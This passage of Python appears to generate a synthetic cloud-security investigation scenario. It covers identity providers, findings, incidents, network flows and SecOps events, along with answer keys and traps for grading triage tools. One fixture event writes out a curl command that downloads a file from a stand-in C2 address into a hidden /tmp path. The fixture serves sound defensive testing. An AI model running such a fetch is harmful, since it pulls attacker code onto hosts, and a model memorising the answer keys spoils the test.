            "tenantId": tenant, "displayName": "Entra ID Exemplo", "securityDefaultsEnabled": False,
            "domains": [{"id": ENTRA["domain"], "authenticationType": "Federated", "federation": {
                "issuerUri": ENTRA["adfs"], "displayName": "AD FS local", "signingCertificate": certificates[0],
                "nextSigningCertificate": certificates[1] if len(certificates) > 1 else None}}]}, entra)

    items.append(tenant_state(IDP_BASELINE, [ENTRA_CERTIFICATE["before"]]))
    items.append(tenant_state(ENTRA_CERTIFICATE["at"], [ENTRA_CERTIFICATE["before"], ENTRA_CERTIFICATE["added"]]))
    for name, method, role in (
            ("renato.exemplo", "#microsoft.graph.microsoftAuthenticatorAuthenticationMethod", "EntraLogisticaAdmin"),
            ("elisa.exemplo", "#microsoft.graph.fido2AuthenticationMethod", "EntraLogisticaLeitura")):
        upn = f"{name}@{ENTRA['domain']}"
        items.append(idp_item("entra_id", "user", f"{entra}/users/{upn}", IDP_BASELINE, {
            "userPrincipalName": upn, "mail": upn, "accountEnabled": True, "memberOf": ["admins-logistica"],
            "directoryRoles": ["Global Administrator"] if role.endswith("Admin") else [],
            "authenticationMethods": [{"@odata.type": method, "createdDateTime": "2026-02-01T12:00:00Z"}],
            "appRoleAssignments": [{"roleArn": f"arn:aws:iam::{logistica}:role/{role}"}]}, entra))

    def mfa_policy(at, exclude):
        return idp_item("entra_id", "policy", f"{entra}/policies/ca-0001", at, {
            "id": "ca-0001", "displayName": "Exigir MFA para administradores da logística", "state": "enabled",
            "grantControls": {"operator": "OR", "builtInControls": ["mfa"]},
            "conditions": {"users": {"includeGroups": ["admins-logistica"], "excludeUsers": exclude},
                           "applications": {"includeApplications": ["All"]}}}, entra)

    items.append(mfa_policy(IDP_BASELINE, []))
    items.append(mfa_policy(ENTRA_EXCLUSION["at"], [f"{ENTRA_EXCLUSION['person']}@{ENTRA['domain']}"]))

    # Google Workspace: the identities of the GCP organization and a context-aware access level.
    ws = WORKSPACE["id"]
    org = scopes["org-sintetica-gcp"]["id"].rsplit("/", 1)[-1]
    items.append(idp_item("google_workspace", "provider", ws, IDP_BASELINE, {
        "domain": WORKSPACE["domain"], "displayName": "Google Workspace exemplo.test", "customerId": "C0synt001", "gcpOrganization": org,
        "twoStepVerification": {"enforced": False}, "passwordPolicy": {"minLength": 12}}, ws))
    for name, admin, enrolled in (("fernanda.exemplo", True, True), ("gabriel.exemplo", False, False)):
        email = f"{name}@{WORKSPACE['domain']}"
        items.append(idp_item("google_workspace", "user", f"{ws}/users/{email}", IDP_BASELINE, {
            "primaryEmail": email, "isAdmin": admin, "isEnrolledIn2Sv": enrolled, "isEnforcedIn2Sv": False,
            "enrolledIn2SvAt": "2026-01-20T10:00:00Z" if enrolled else None, "suspended": False,
            "groups": ["eng-dados"]}, ws))
    items.append(idp_item("google_workspace", "policy", f"{ws}/policies/acesso-console-gcp", IDP_BASELINE, {
        "name": "accessPolicies/1/accessLevels/acesso_console_gcp", "title": "acesso-console-gcp",
        "basic": {"conditions": [{"ipSubnetworks": ["198.51.100.0/24"]}]}, "groups": ["eng-dados"],
        "require2sv": False}, ws))
    return items


def expected_identity_provider(scopes, derived):
    """What the load of the identity configuration must give (checked by tests/test_identity_provider_config.py)."""
    from context.idp_history import sso_role

    pagamentos = scopes["pagamentos-prod"]["ref"]
    carla = f"{KEYCLOAK['id']}/users/{MFA_SWAP['person']}"
    bruno = f"{ENTRA['id']}/users/{ENTRA_EXCLUSION['person']}@{ENTRA['domain']}"
    return {
        "changes": len(derived["idp_config"]),
        "providers": sorted([KEYCLOAK["id"], ENTRA["id"], WORKSPACE["id"], f"saml:{ENTRA['adfs']}",
                             f"arn:aws:iam::{pagamentos}:saml-provider/{UNKNOWN_SAML['name']}"]),
        "sso": {"role": sso_role(pagamentos, "AdministratorAccess")[0], "person": carla, "provider": KEYCLOAK["id"]},
        "mfa_swap": {"target": carla, "at": MFA_SWAP["added"]},
        "password_policy": {"target": KEYCLOAK["id"], "at": PASSWORD_POLICY["at"], **PASSWORD_POLICY},
        "excluded": {"person": bruno, "policy": f"{ENTRA['id']}/policies/ca-0001", "at": ENTRA_EXCLUSION["at"]},
        "unknown_provider": {"id": f"arn:aws:iam::{pagamentos}:saml-provider/{UNKNOWN_SAML['name']}",
                             "account": scopes["pagamentos-prod"]["id"], "at": UNKNOWN_SAML["at"]},
        "certificate": {"target": ENTRA["id"], "at": ENTRA_CERTIFICATE["at"], "added": ENTRA_CERTIFICATE["added"]},
        "entra_trusted_by": scopes["logistica-prod"]["id"],
        "root_without_mfa": f"arn:aws:iam::{scopes[ROOT_WITHOUT_MFA]['ref']}:root",
    }


def build_facts(rng, g, scopes, resources, images, repos):
    findings, counter = [], [0]

    def finding(type_, source, target_id, title, severity, cve=None, state="open", days_ago=30, **extra):
        counter[0] += 1
        target = g.nodes[target_id]
        doc = {
            "@timestamp": iso(REF - timedelta(days=days_ago)),
            "event": {"dataset": f"synthetic.{source}"},
            "title": title,
            "vulnerability": {"severity": severity, **({"id": cve} if cve else {})},
            "context": {
                "id": f"ACH-SYNT-{counter[0]:05d}",
                "type": type_,
                "state": state,
                "target": {"id": target_id, "type": target["type"], "name": target["props"].get("name")},
                "synthetic": True,
                **extra,
            },
        }
        if "cloud_provider" in target["props"] and "scope_name" in target["props"]:
            e = scopes[target["props"]["scope_name"]]
            doc["cloud"] = {"provider": e["cloud"], "account": {"id": e["ref"]}}
        findings.append(doc)
        return doc["context"]["id"]

    checkout = resources[("pagamentos-prod", "api-checkout")]
    # Planted: the story of the scenario.
    finding("CodeFinding", "snyk", repos["api-checkout"], "Dependência com execução remota de código",
           "critical", cve="CVE-0000-10001", days_ago=12, public_exploit=True, fixed_in_version="1.9.0")
    finding("CodeFinding", "snyk", repos["api-checkout"], "Registro de dados sensíveis em log", "medium", days_ago=60)
    finding("InfraVulnerability", "tenable_vm", images[("pagamentos-prod", "api-checkout")],
           "Imagem base com biblioteca de TLS vulnerável", "high", cve="CVE-0000-10002", days_ago=25)
    finding("PostureFinding", "tenable_cs", checkout, "Workload executa como root", "medium", days_ago=90)
    finding("PostureFinding", "tenable_cs", resources[("pagamentos-prod", "db-pagamentos")],
           "Banco sem criptografia em repouso", "high", days_ago=120)
    finding("PostureFinding", "tenable_cs", resources[("pagamentos-prod", "comprovantes-pagamentos")],
           "Bucket sem bloqueio de acesso público", "critical", days_ago=45)
    finding("PostureFinding", "tenable_cs", resources[("plataforma-shared", "logs-centralizados")],
           "Bucket de logs sem retenção definida", "low", days_ago=200)
    finding("PostureFinding", "tenable_cs", checkout, "Limite de recursos não definido", "low",
           state="fixed", days_ago=150)

    # Background noise.
    sources = {"CodeFinding": "snyk", "PostureFinding": "tenable_cs", "InfraVulnerability": "tenable_vm"}
    targets = {
        "CodeFinding": sorted(repos.values()),
        "PostureFinding": sorted(resources.values()),
        "InfraVulnerability": sorted(set(images.values()))
        + sorted(i for i, n in g.nodes.items() if n["type"] == "VirtualMachine"),
    }
    for _ in range(160):
        type_ = rng.choice(list(sources))
        finding(type_, sources[type_], rng.choice(targets[type_]), rng.choice(TITLES[type_]),
               rng.choices(SEVERITIES, weights=[1, 3, 5, 4])[0],
               cve=f"CVE-0000-{rng.randint(20000, 29999)}" if type_ != "PostureFinding" else None,
               state=rng.choices(["open", "fixed"], weights=[3, 1])[0], days_ago=rng.randint(1, 300))

    def incident(n, title, description, technique, targets_, days_ago, resolution):
        return {
            "@timestamp": iso(REF - timedelta(days=days_ago)),
            "title": title, "description": description, "technique": technique, "resolution": resolution,
            "closed_at": iso(REF - timedelta(days=days_ago - 2)),
            "context": {"id": f"INC-SYNT-{n:04d}", "type": "Incident",
                         "target": {"id": targets_}, "synthetic": True},
        }

    incidents = [
        incident(1, "Credencial exposta em log da api-checkout",
                  "Token de serviço apareceu em log de aplicação enviado ao bucket de logs.",
                  "T1552.001", [checkout, resources[("plataforma-shared", "logs-centralizados")]], 95,
                  "Token rotacionado e mascaramento de log aplicado na versão 1.7.0."),
        incident(2, "Acesso SSH suspeito ao bastion",
                  "Tentativas repetidas de login a partir de endereço externo.",
                  "T1110", [resources[("pagamentos-prod", "bastion-pagamentos")]], 40,
                  "Regra de rede restrita à VPN corporativa."),
        incident(3, "Mineração de criptomoeda em instância de teste",
                  "Uso anormal de CPU em máquina sem dono identificado.",
                  "T1496", [resources[("sandbox-legado", "teste-antigo-01")]], 210,
                  "Instância desligada. Dono não localizado."),
        incident(4, "Bucket de etiquetas listado publicamente",
                  "Objetos acessíveis sem autenticação por erro de política.",
                  "T1530", [resources[("logistica-prod", "etiquetas-logistica")]], 130,
                  "Política corrigida e bloqueio de acesso público ativado."),
    ]

    def risk(n, title, description, severity, bu):
        return {
            "@timestamp": iso(REF - timedelta(days=180)),
            "title": title, "description": description, "severity": severity,
            "context": {"id": f"RSK-SYNT-{n:04d}", "type": "Risk",
                         "target": {"id": [bu_id(bu)]}, "synthetic": True},
        }

    risks = [
        risk(1, "Exposição de dados de cartão por falha em API pública",
              "As APIs de pagamento processam dados de cartão e estão expostas à internet.", "high", "Pagamentos"),
        risk(2, "Indisponibilidade do checkout em datas de pico",
              "Dependência de um único cluster para o fluxo de compra.", "medium", "Pagamentos"),
        risk(3, "Vazamento de endereços de clientes", "Etiquetas contêm dados pessoais.", "high", "Logística"),
        risk(4, "Uso de dados de produção em treino de modelos",
              "Conjuntos de dados copiados para ambiente de desenvolvimento.", "medium", "Analytics"),
        risk(5, "Recursos sem responsável definido", "Contas antigas sem dono mapeado.", "medium", "Corporativo"),
    ]
    return findings, incidents, risks


def raw_sources(rng, g, identities, resources, findings):
    """The data in the native format of each source, as it arrives through the integrations.

    snyk, tenable_vm and tenable_cs are the findings written the way each vendor
    writes them; the adapters in ontology/adapters/ bring them back to the
    canonical model. compute_inventory carries the identity of each compute.
    fonte_x is a new source, without an adapter, that the discovery must understand.
    """
    vm_ip = {a["from"]: g.nodes[a["to"]]["props"]["value"] for a in g.edges
             if a["relationship"] == "HAS_ADDRESS" and g.nodes[a["from"]]["type"] == "VirtualMachine"}
    raw = {"snyk": [], "tenable_vm": [], "tenable_cs": []}
    for a in findings:
        c, source = a["context"], a["event"]["dataset"].split(".", 1)[1]
        target = c["target"]["id"]
        base = {"@timestamp": a["@timestamp"], "event": {"dataset": a["event"]["dataset"]}}
        if "cloud" in a:
            base["cloud"] = a["cloud"]
        sev, cve = a["vulnerability"]["severity"], a["vulnerability"].get("id")
        if source == "snyk":
            issue = {"id": c["id"], "title": a["title"], "severity": sev,
                     "status": "open" if c["state"] == "open" else "resolved"}
            if cve:
                issue["cve"] = cve
            if "public_exploit" in c:
                issue["exploit"] = c["public_exploit"]
            if "fixed_in_version" in c:
                issue["fixed_in"] = c["fixed_in_version"]
            doc = {**base, "issue": issue, "org": {"slug": "org-sintetica"},
                   "project": {"name": target.removeprefix("https://github.com/"), "origin": "github"}}
        elif source == "tenable_vm":
            asset = {"uuid": hashlib.md5(target.encode()).hexdigest()}
            if c["target"]["type"] == "VirtualMachine":
                asset["cloud"] = {"instance_id": target.rsplit("/", 1)[1]}
                asset["ipv4"] = vm_ip[target]
            else:
                asset["image"] = {"digest": f"{g.nodes[target]['props']['name']}@{target}"}
            doc = {**base, "finding_id": c["id"], "plugin": {"name": a["title"]},
                   "vulnerability": {"severity": sev, **({"id": cve} if cve else {})},
                   "state": "open" if c["state"] == "open" else "fixed", "asset": asset}
        else:
            doc = {**base, "finding": {"id": c["id"], "title": a["title"], "severity": sev,
                                       "status": "OPEN" if c["state"] == "open" else "RESOLVED"},
                   "resource": {"id": target, "type": c["target"]["type"].lower()}}
        raw[source].append(doc)

    raw["compute_inventory"] = [
        {"@timestamp": START, "observado_desde": START, "compute_id": resources[key], "principal": iid}
        for key, iid in sorted(identities.items())]

    # source_x: observed connections from compute to databases, with opaque field names.
    links = [
        (("pagamentos-prod", "api-checkout"), ("pagamentos-prod", "db-pagamentos")),
        (("pagamentos-prod", "api-antifraude"), ("pagamentos-prod", "db-pagamentos")),
        (("pagamentos-prod", "worker-conciliacao"), ("pagamentos-prod", "db-pagamentos")),
        (("pagamentos-prod", "notifica-pagamento"), ("pagamentos-prod", "db-pagamentos")),
        (("pagamentos-dev", "api-checkout"), ("pagamentos-dev", "db-pagamentos-dev")),
        (("synt-analytics-prod", "etl-vendas"), ("synt-analytics-prod", "sql-relatorios")),
    ]
    raw["source_x"] = []
    for n in range(6):
        for origin, dest in links:
            raw["source_x"].append({
                "ts": iso(REF - timedelta(hours=6 * n + len(raw["source_x"]))),
                "hx_ref": resources[origin].upper(),   # disguised ID: only matches after lowercasing
                "dbx": resources[dest],
                "nm": origin[1],                      # short name: matches Repo and Workload
                "tier": "prod" if origin[0].endswith("prod") else "dev",
                "cnt": rng.randint(1, 500),
            })
    return raw


def discovery_answer_key():
    """What the discovery must propose and what it must refuse, from the generator's plan."""
    return {
        "mappings": [
            {"source": "source_x", "field": "hx_ref", "type": "Compute", "value": "lowercase", "key": "id"},
            {"source": "source_x", "field": "dbx", "type": "Database", "value": "identity", "key": "id"},
        ],
        "relationships": [
            {"source": "source_x", "from": "Compute", "to": "Database", "kind": "new_relationship",
             "subtypes_of": ["Function", "Workload"]},
        ],
        "rediscovery": {
            "remove": {"relationship": "USES_IDENTITY", "rule": ["compute_inventory", "compute_uses_identity_identity"],
                        "entity": ["snyk", "repository"]},
            "mappings": [{"source": "snyk", "field": "project.name", "type": "Repository",
                             "value": "repo_url", "key": "id"}],
            "relationships": [{"source": "compute_inventory", "from": "Compute", "to": "Identity",
                          "kind": "new_relationship", "original": "USES_IDENTITY"}],
        },
        # True, but not required: the account of a finding and the LOCATED_IN rule it suggests.
        "acceptable": {
            "mappings": [{"field": "cloud.account.id", "type": "Scope"}],
            "relationships": [{"kind": "rule", "relationship": "LOCATED_IN"}],
        },
        "traps": [
            {"source": "source_x", "field": "nm", "reason": "ambiguous"},
            {"source": "source_x", "field": "tier", "reason": "low_cardinality"},
            {"source": "source_x", "field": "cnt", "reason": "no_match"},
            {"source": "tenable_vm", "field": "asset.uuid", "reason": "no_match"},
            {"source": "tenable_vm", "field": "asset.ipv4", "reason": "ambiguous_values"},
        ],
    }


def bu_id(name):
    table = str.maketrans("áàãâéêíóôõúç", "aaaaeeiooouc")
    return "bu:" + name.lower().translate(table).replace(" ", "-")


def build_answer_key(g, scopes, resources, identities, images, repos, findings, incidents, risks):
    """What the investigation of the scenario must find. Computed from the generator's plan,
    independently of the tools that will be tested."""
    checkout = resources[("pagamentos-prod", "api-checkout")]
    identity = identities[("pagamentos-prod", "api-checkout")]
    cross = identity_id("aws", "222222222201", "conciliacao-cross")
    image = images[("pagamentos-prod", "api-checkout")]
    repo = repos["api-checkout"]
    reach = sorted([
        resources[("pagamentos-prod", "db-pagamentos")],
        resources[("pagamentos-prod", "comprovantes-pagamentos")],
        resources[("plataforma-shared", "logs-centralizados")],
    ])

    def open_findings(targets):
        return sorted(a["context"]["id"] for a in findings
                      if a["context"]["state"] == "open" and a["context"]["target"]["id"] in targets)

    return {
        "ip": SCENARIO_IP,
        "at": SCENARIO_TIME,
        "scope_hint": "pagamentos-prod",
        "technique": "T1071",
        "expected": {
            "network": "vpc-pagamentos-prod",
            "address": f"vpc-pagamentos-prod/{SCENARIO_IP}",
            "resource": checkout,
            "pod": "api-checkout-7c9f8-x2k4q",
            "scope": scopes["pagamentos-prod"]["id"],
            "cloud": "aws",
            "environment": "production",
            "hierarchy": sorted([AWS_OU_PROD, AWS_ORG]),
            "cluster": resources[("pagamentos-prod", "eks-pagamentos")],
            "image": image,
            "repository": repo,
            "identity": identity,
            "assumable_identities": [cross],
            "reach": reach,
            "business_unit": {"id": bu_id("Pagamentos"), "origin_level": "scope"},
            "owner": {"id": "time-pagamentos@exemplo.test", "origin_level": "scope"},
            "facts": {
                "resource_findings": open_findings({checkout}),
                "image_findings": open_findings({image}),
                "repository_findings": open_findings({repo}),
                "reach_findings": open_findings(set(reach)),
                "business_unit_risks": sorted(r["context"]["id"] for r in risks
                                       if bu_id("Pagamentos") in r["context"]["target"]["id"]),
                "previous_incidents": sorted(i["context"]["id"] for i in incidents
                                                if checkout in i["context"]["target"]["id"]),
            },
        },
        "attack_paths": expected_attack_paths(g, resources, identities, images, repos, findings),
        "triages": expected_triages(g, resources, identities, images, findings, incidents),
        "traps": {
            "closed_exposure": {"entry": entry_point_id("222222222202", "lb-api-checkout-dev"),
                                "resource": resources[("pagamentos-dev", "api-checkout")]},
            "before": {"at": "2026-11-19T12:00:00Z",
                      "resource": resources[("pagamentos-prod", "worker-conciliacao")]},
            "after": {"at": "2026-11-20T15:00:00Z",
                       "resource": resources[("pagamentos-prod", "api-antifraude")]},
            "interval_without_owner": "2026-11-19T22:12:00Z",
            "without_scope_hint": sorted([checkout, resources[("synt-analytics-prod", "etl-vendas")]]),
            "unknown_ip": "10.99.99.99",
        },
    }


def expected_triages(g, resources, identities, images, findings, incidents):
    """What the triage patterns of an identity, a credential and an image must find at the scenario time
    (openspec/changes/archive/2026-12-01-more-triage-patterns), walked over the generator's own edges, not by the code under test."""
    in_force = lambda e: e["props"]["since"] <= SCENARIO_TIME and (e["props"]["until"] is None
                                                                   or e["props"]["until"] > SCENARIO_TIME)
    # USES_IDENTITY arrives through the inventory source (an adapter), so it comes from the plan's mapping here.
    edges = [e for e in g.edges if in_force(e)] + [
        {"from": resources[k], "relationship": "USES_IDENTITY", "to": v} for k, v in identities.items() if k in resources]
    out = lambda rel, ids: sorted({e["to"] for e in edges if e["relationship"] == rel and e["from"] in ids})
    into = lambda rel, ids: sorted({e["from"] for e in edges if e["relationship"] == rel and e["to"] in ids})

    def assumable(ids):
        found, frontier = set(), set(ids)
        for _ in range(3):  # max_depth of the patterns
            frontier = set(out("CAN_ASSUME", frontier)) - found - set(ids)
            found |= frontier
        return sorted(found)

    def open_findings(targets):
        return sorted(f["context"]["id"] for f in findings
                      if f["context"]["state"] == "open" and f["context"]["target"]["id"] in targets)

    def incidents_of(targets):
        return sorted(i["context"]["id"] for i in incidents if set(i["context"]["target"]["id"]) & set(targets))

    def from_identity(identity_ids):
        users = into("USES_IDENTITY", identity_ids)
        assumed = assumable(identity_ids)
        reach = out("ACCESSES", set(identity_ids) | set(assumed))
        return users, assumed, reach

    role = identities[("pagamentos-prod", "api-checkout")]
    users, assumed, reach = from_identity([role])
    identity = {"start": role, "scope_hint": "pagamentos-prod",
                "hops": {"scope": out("LOCATED_IN", [role]), "resource": users,
                         "credentials": into("AUTHENTICATES_AS", [role]), "assumable_identities": assumed,
                         "reach": reach},
                "facts": {"identity_incidents": incidents_of([role]), "resource_findings": open_findings(users),
                          "reach_findings": open_findings(reach), "reach_incidents": incidents_of(reach)}}

    key = "AKIASYNTEXEMPLO00001"
    person = out("AUTHENTICATES_AS", [key])
    users, assumed, reach = from_identity(person)
    credential = {"start": key,
                  "hops": {"identity": person, "scope": out("LOCATED_IN", person), "resource": users,
                           "assumable_identities": assumed, "reach": reach},
                  "facts": {"credential_incidents": incidents_of([key]), "identity_incidents": incidents_of(person),
                            "reach_findings": open_findings(reach)}}

    def image_triage(image):
        runs = into("RUNS_IMAGE", [image])
        repository = out("BUILT_FROM", [image])
        acting = out("USES_IDENTITY", runs)
        _, assumed, reach = from_identity(acting)
        return {"start": image,
                "hops": {"repository": repository, "resource": runs, "scope": out("LOCATED_IN", runs),
                         "identity": acting, "assumable_identities": assumed, "reach": reach},
                "facts": {"image_findings": open_findings([image]), "repository_findings": open_findings(repository),
                          "resource_findings": open_findings(runs), "resource_incidents": incidents_of(runs)}}

    return {"identity": identity, "credential": credential,
            "image": image_triage(images[("pagamentos-prod", "api-checkout")]),
            "other_tag": image_triage(images[("pagamentos-dev", "api-checkout")])}


# Crown jewels declared in ontology/crown_jewels.yaml (kept in step with it by the tests).
CROWN_JEWELS = {"dados-de-cartao": {"impact": 1.0, "targets": [("pagamentos-prod", "db-pagamentos"),
                                                                ("pagamentos-prod", "comprovantes-pagamentos")]}}
# The weights of context/attack_paths.yaml, repeated here so that the answer key does not use the code under test.
EXPOSURE_WEIGHT = {"load_balancer": 1.0, "public_ip": 0.9, None: 1.0}
ACCESS_WEIGHT = {"admin": 1.0, "write": 0.8, "read": 0.6}
LATERAL_WEIGHT = {"public_exploit": 0.9, "critical": 0.7, "none": 0.4}
LATERAL_WINDOW = timedelta(days=30)  # observed_within of the lateral hop of CAMINHO-ATAQUE


def expected_attack_paths(g, resources, identities, images, repos, findings):
    """The attack paths at the scenario time, from the generator's plan: exposure in force, the compute it
    reaches, its identity (one CAN_ASSUME at most here) and what that reaches, ending at a crown jewel."""
    jewels = {resources[t]: (cid, c["impact"]) for cid, c in CROWN_JEWELS.items() for t in c["targets"]}
    in_force = lambda e: e["props"]["since"] <= SCENARIO_TIME and (e["props"]["until"] is None
                                                                   or e["props"]["until"] > SCENARIO_TIME)
    edges = lambda rel: [e for e in g.edges if e["relationship"] == rel and in_force(e)]
    by_key = {v: k for k, v in resources.items()}
    image_of = {resources[k]: v for k, v in images.items()}
    repo_of = {e["from"]: e["to"] for e in g.edges if e["relationship"] == "BUILT_FROM"}

    def exploitable(compute):
        targets = {compute, image_of.get(compute), repo_of.get(image_of.get(compute))} - {None}
        return sorted(f["context"]["id"] for f in findings if f["context"]["state"] == "open"
                      and f["context"]["target"]["id"] in targets
                      and (f["context"].get("public_exploit") or f["vulnerability"]["severity"] == "critical"))

    # One lateral step: the internal flows from the exposed compute to another compute, seen in the window
    # that ends at the scenario time (from the flow plan and the address holders, not from the load).
    window_start = iso(datetime.fromisoformat(SCENARIO_TIME.replace("Z", "+00:00")) - LATERAL_WINDOW)
    talked_to = {}
    for r in flow_records(g, resources):
        source = holder_at(g, f"{r['network']}/{r['src_ip']}", r["start"])
        peer = holder_at(g, f"{r['network']}/{r['dst_ip']}", r["start"])
        if source and peer and peer != source and r["start"] <= SCENARIO_TIME and r["end"] > window_start:
            talked_to.setdefault(source, set()).add(peer)

    def weight(found):
        return 1.0 if any(f["context"].get("public_exploit") for f in findings
                          if f["context"]["id"] in found) else (0.7 if found else 0.2)

    def lateral_weight(found):
        return {1.0: LATERAL_WEIGHT["public_exploit"], 0.7: LATERAL_WEIGHT["critical"],
                0.2: LATERAL_WEIGHT["none"]}[weight(found)]

    paths = []
    for exposure in edges("EXPOSES"):
        reached, node = exposure["to"], g.nodes[exposure["to"]]
        kind = node["props"]["kind"] if node["type"] == "EntryPoint" else (
            "public_ip" if node["type"] in ("VirtualMachine", "Workload", "Function", "Cluster") else None)
        if reached in jewels:
            cid, impact = jewels[reached]
            paths.append({"crown_jewel": cid, "entry": None, "compute": None, "identity": None, "target": reached,
                          "lateral": None, "exploitable_by": [], "lateral_exploitable_by": [],
                          "score": round(100 * EXPOSURE_WEIGHT[kind] * 1.0 * impact * 0.6)})
            continue
        computes = [e["to"] for e in edges("ROUTES_TO") if e["from"] == reached] if kind == "load_balancer" \
            else [reached]
        for compute in computes:
            found = exploitable(compute)
            for lateral in [None, *sorted(talked_to.get(compute, ()))]:
                acting = lateral or compute
                identity = identities.get(by_key.get(acting))
                lateral_found = exploitable(lateral) if lateral else []
                factor = lateral_weight(lateral_found) if lateral else 1.0
                for access in [e for e in edges("ACCESSES") if e["from"] == identity and e["to"] in jewels]:
                    cid, impact = jewels[access["to"]]
                    paths.append({"crown_jewel": cid, "entry": reached if kind == "load_balancer" else None,
                                  "compute": compute, "lateral": lateral, "identity": identity, "target": access["to"],
                                  "exploitable_by": found, "lateral_exploitable_by": lateral_found,
                                  "score": round(100 * EXPOSURE_WEIGHT[kind] * weight(found) * impact
                                                 * ACCESS_WEIGHT[access["props"]["level"]] * factor)})
    return sorted(paths, key=lambda p: (-p["score"], p["target"], p["compute"] or "", p["lateral"] or ""))


# Network flows (openspec/changes/network-flows): VPC flow records around the alert. The scenario IP talks
# to a documentation-range address (the C2), to another workload of the same network, and, after it was
# reassigned, to something else (a trap for the time); one flow happens while nobody held the IP.
C2_DESTINATION = "203.0.113.50"


def holder_at(g, address_id, at):
    """The resource that held the address at the instant (from the generator's own edges)."""
    for e in g.edges:
        p = e["props"]
        if e["relationship"] == "HAS_ADDRESS" and e["to"] == address_id and p["since"] <= at and (
                p["until"] is None or p["until"] > at):
            return e["from"]
    return None


def address_of(g, resource, network, at):
    for e in g.edges:
        p = e["props"]
        if (e["relationship"] == "HAS_ADDRESS" and e["from"] == resource and e["to"].startswith(f"{network}/")
                and p["since"] <= at and (p["until"] is None or p["until"] > at)):
            return e["to"].split("/", 1)[1]
    return None


def flow_records(g, resources):
    network = "vpc-pagamentos-prod"
    antifraude = resources[("pagamentos-prod", "api-antifraude")]
    peer_ip = address_of(g, antifraude, network, "2026-11-20T03:00:00Z")
    plan = [  # (flow id, start, seconds, source ip, source port, destination ip, destination port, bytes, packets)
        ("flow-0001", "2026-11-20T02:50:00Z", 60, SCENARIO_IP, 41012, C2_DESTINATION, 443, 18420, 41),
        ("flow-0002", "2026-11-20T03:05:00Z", 60, SCENARIO_IP, 41388, C2_DESTINATION, 443, 22105, 52),
        ("flow-0003", "2026-11-20T03:19:00Z", 60, SCENARIO_IP, 41790, C2_DESTINATION, 443, 19877, 47),
        ("flow-0004", "2026-11-20T03:10:00Z", 5, SCENARIO_IP, 50110, peer_ip, 8080, 3120, 12),
        ("flow-0005", "2026-11-20T10:00:00Z", 30, SCENARIO_IP, 44001, "198.51.100.7", 443, 5400, 18),
        ("flow-0006", "2026-11-19T22:12:00Z", 10, SCENARIO_IP, 39999, "203.0.113.99", 443, 900, 6),
    ]
    out = []
    for flow_id, start, seconds, src, sport, dst, dport, size, packets in plan:
        end = iso(datetime.fromisoformat(start.replace("Z", "+00:00")) + timedelta(seconds=seconds))
        out.append({"flow_id": flow_id, "network": network, "src_ip": src, "src_port": sport, "dst_ip": dst,
                    "dst_port": dport, "protocol": "tcp", "bytes": size, "packets": packets, "start": start,
                    "end": end, "action": "ACCEPT", "synthetic": True})
    return out


def expected_flows(g, resources, records):
    """What the flow load must build, from the generator's plan (not from the code under test)."""
    network = "vpc-pagamentos-prod"
    owner = lambda r: holder_at(g, f"{network}/{r['src_ip']}", r["start"])
    c2 = [r for r in records if r["dst_ip"] == C2_DESTINATION]
    return {
        "c2": {"resource": owner(c2[0]), "destination": f"external:{C2_DESTINATION}", "port": "443",
               "flows": len(c2), "bytes": sum(r["bytes"] for r in c2), "since": c2[0]["start"], "until": c2[-1]["end"],
               "flow_ids": [r["flow_id"] for r in c2]},
        "internal": {"flow_id": "flow-0004", "resource": owner(records[3]),
                     "destination": resources[("pagamentos-prod", "api-antifraude")]},
        "trap": {"flow_id": "flow-0005", "resource": resources[("pagamentos-prod", "api-antifraude")]},
        "orphans": ["flow-0006"],
    }


# Security events (openspec/changes/secops-events): the events Google SecOps would keep, in its UDM format, never
# loaded into the stores; context/events.py reads them from events.json. Before the alert, a process of the exposed
# api-checkout calls the C2 destination; ana.exemplo logs in from an address she never used and reads the receipts
# bucket. Traps: api-checkout two days before, api-antifraude in the same window, and the api-checkout of the dev
# account (same name, another ID) at the same time.
EVENTS_WINDOW = ("2026-11-20T01:00:00Z", "2026-11-20T03:42:00Z")  # 2 hours before the alert, 30 minutes after
USUAL_IP, NEW_IP = "198.51.100.20", "192.0.2.77"


def security_events(scopes, resources):
    account = scopes["pagamentos-prod"]["ref"]
    ana = f"arn:aws:iam::{account}:user/ana.exemplo"
    bucket = resources[("pagamentos-prod", "comprovantes-pagamentos")]

    def host(resource, ip=None):
        return {"hostname": resource.rsplit("/", 1)[1], "asset_id": resource, **({"ip": [ip]} if ip else {})}

    def user(arn, ip):
        return {"user": {"userid": arn, "user_display_name": arn.rsplit("/", 1)[1]}, "ip": [ip]}

    def event(n, type_, at, product, principal, target, **extra):
        return {"metadata": {"id": f"EVT-SYNT-{n:04d}", "event_type": type_, "event_timestamp": at,
                             "product_name": product, "synthetic": True},
                "principal": principal, "target": target, **extra}

    checkout = resources[("pagamentos-prod", "api-checkout")]
    curl = {"command_line": f"curl -s https://{C2_DESTINATION}/k -o /tmp/.k", "file": {"full_path": "/usr/bin/curl"}}
    return [
        event(1, "PROCESS_LAUNCH", "2026-11-20T03:04:30Z", "Runtime de container", host(checkout, SCENARIO_IP),
              {"ip": [C2_DESTINATION]}, process=curl),
        event(2, "NETWORK_CONNECTION", "2026-11-20T03:05:00Z", "Runtime de container", host(checkout, SCENARIO_IP),
              {"ip": [C2_DESTINATION], "port": 443}, network={"ip_protocol": "TCP", "direction": "OUTBOUND"}),
        event(3, "USER_LOGIN", "2026-11-20T01:40:00Z", "AWS Console", user(ana, USUAL_IP), {"application": "aws"},
              security_result=[{"action": ["ALLOW"]}]),
        event(4, "USER_LOGIN", "2026-11-20T02:58:00Z", "AWS Console", user(ana, NEW_IP), {"application": "aws"},
              security_result=[{"action": ["ALLOW"], "summary": "primeiro login deste endereço"}]),
        event(5, "USER_RESOURCE_ACCESS", "2026-11-20T03:01:00Z", "AWS Console", user(ana, NEW_IP),
              {"resource": {"name": bucket.rsplit(":", 1)[1], "product_object_id": bucket}},
              security_result=[{"action": ["ALLOW"]}]),
        event(6, "PROCESS_LAUNCH", "2026-11-18T03:05:00Z", "Runtime de container", host(checkout, SCENARIO_IP),
              {"ip": ["10.20.9.9"]}, process={"command_line": "/app/healthcheck"}),
        event(7, "PROCESS_LAUNCH", "2026-11-20T03:06:00Z", "Runtime de container",
              host(resources[("pagamentos-prod", "api-antifraude")]), {}, process={"command_line": "/app/score"}),
        event(8, "PROCESS_LAUNCH", "2026-11-20T03:05:00Z", "Runtime de container",
              host(resources[("pagamentos-dev", "api-checkout")]), {}, process={"command_line": "/app/migrate"}),
    ]


def expected_events(scopes, resources, events):
    """The events each entity has in the window of the alert, from the generator's plan, and the traps."""
